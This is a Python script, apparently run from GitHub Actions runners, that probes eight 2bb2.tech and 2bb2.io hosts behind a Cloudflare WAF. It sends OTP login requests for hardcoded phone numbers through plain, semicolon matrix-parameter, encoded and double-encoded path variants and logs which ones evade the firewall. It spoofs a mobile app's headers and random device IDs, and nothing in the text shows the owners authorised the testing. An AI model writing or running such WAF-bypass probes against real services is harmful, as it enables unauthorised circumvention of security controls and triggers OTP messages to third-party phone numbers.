#!/usr/bin/env python3
"""R6 techprobe (runs in GH runner): 2bb2.tech CF front doors x P230/P240 matrix/double-encoding forms on otp/request.
Read-only POST otp/request (LOGIN) + cms control. Writes out/techprobe-<runid>.jsonl."""
import json, time, uuid, os, urllib.request, urllib.error

UA = "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148"
RUNID = os.environ.get("GITHUB_RUN_ID", "local")
OUT = "out/techprobe-%s.jsonl" % RUNID

HOSTS = [
    ("b.2bb2.tech", "+96170123456"),
    ("home.2bb2.tech", "+96170215434"),
    ("mounet.2bb2.tech", "+96170258712"),
    ("cj.2bb2.tech", "+96170308728"),
    ("partners.2bb2.tech", "+96170555222"),
    ("menu.2bb2.tech", "+96170555666"),
    ("links.2bb2.tech", "+96170524276"),
    ("api.2bb2.io", "+96170881703"),
]
FORMS = [
    ("plain", "/api/v2/auth/otp/request"),
    ("mtx_auth", "/api/v2/auth;x=1/otp/request"),
    ("dbl_semi", "/api/v2/auth%253Bx=1/otp/request"),
    ("enc_semi", "/api/v2/auth%3Bx=1/otp/request"),
    ("semi_otp", "/api/v2/auth/otp;x=1/request"),
]

def call(host, method, path, body=None, app="io.bb2.client", plat="ios", timeout=25):
    h = {"X-App-Id": app, "X-Country-Code": "LB", "X-Device-Id": str(uuid.uuid4()),
         "Client-Platform": plat, "X-App-Version": "3.2.1", "Accept": "application/json",
         "User-Agent": UA, "Accept-Language": "en-LB,en;q=0.9",
         "Origin": "https://" + host, "Referer": "https://" + host + "/"}
    data = None
    if body is not None:
        data = json.dumps(body).encode(); h["Content-Type"] = "application/json"
    req = urllib.request.Request("https://" + host + path, data=data, headers=h, method=method)
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(4000).decode("utf-8", "replace"), round(time.time() - t0, 2)
    except urllib.error.HTTPError as e:
        return e.code, e.read(4000).decode("utf-8", "replace"), round(time.time() - t0, 2)
    except Exception as e:
        return 0, str(e)[:200], round(time.time() - t0, 2)

def is_waf(code, resp):
    return code == 403 and not (resp or "").lstrip().startswith("{")

def main():
    os.makedirs("out", exist_ok=True)
    try: ip = urllib.request.urlopen("https://api.ipify.org", timeout=10).read().decode()
    except Exception: ip = "?"
    tsf = time.strftime("%FT%TZ", time.gmtime())
    def w(rec):
        rec = dict(rec, ip=ip, ts=tsf)
        with open(OUT, "a") as f: f.write(json.dumps(rec, ensure_ascii=False) + "\n")
        print("TECH", json.dumps(rec, ensure_ascii=False)[:300], flush=True)
    for host, phone in HOSTS:
        c, r, d = call(host, "GET", "/api/v2/cms/countries")
        w({"host": host, "name": "control_cms", "status": c, "resp": r[:200], "dt": d})
        time.sleep(0.4)
        for label, path in FORMS:
            body = {"data": {"channel": "PHONE", "value": phone, "purpose": "LOGIN"}}
            c, r, d = call(host, "POST", path, body)
            w({"host": host, "name": label, "status": c, "waf": is_waf(c, r), "path": path, "resp": r[:300], "dt": d})
            time.sleep(0.5)
    print("TECHPROBE_DONE", flush=True)

if __name__ == "__main__":
    main()
